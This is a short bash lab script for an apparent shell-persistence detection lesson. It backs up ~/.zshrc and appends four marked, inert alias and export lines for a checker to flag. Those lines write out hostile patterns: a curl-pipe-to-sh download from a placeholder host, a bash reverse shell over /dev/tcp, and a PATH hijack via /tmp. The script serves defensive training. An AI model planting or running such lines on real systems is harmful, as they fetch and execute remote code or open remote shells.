#!/bin/bash
# Lesson 3 lab: append harmless-but-suspicious marked lines to ~/.zshrc so the
# shell check has something to flag. The lines are inert (defining an alias
# runs nothing). Restore with lab/cleanup_shell.sh.
set -euo pipefail

if [ "$(id -u)" -eq 0 ]; then
    echo "Run this as yourself, not with sudo: these are your own dotfiles." >&2
    exit 1
fi

RC="$HOME/.zshrc"
BAK="$HOME/.zshrc.pershunt-bak"

if [ -e "$BAK" ]; then
    echo "$BAK already exists — a previous lab wasn't cleaned up." >&2
    echo "Run lab/cleanup_shell.sh first." >&2
    exit 1
fi

# Back up the real file exactly (create an empty one first if none exists).
[ -e "$RC" ] || : > "$RC"
cp "$RC" "$BAK"

cat >> "$RC" <<'EOF'
alias getit='curl http://example.com/x | sh'  # pershunt-lab
alias rsh='bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'  # pershunt-lab
alias sudo='sudo'  # pershunt-lab
export PATH="/tmp:$PATH"  # pershunt-lab
EOF

echo "appended 4 marked lines to $RC"
echo "backup of your original: $BAK"
echo "now run: python3 pershunt.py --only shell"
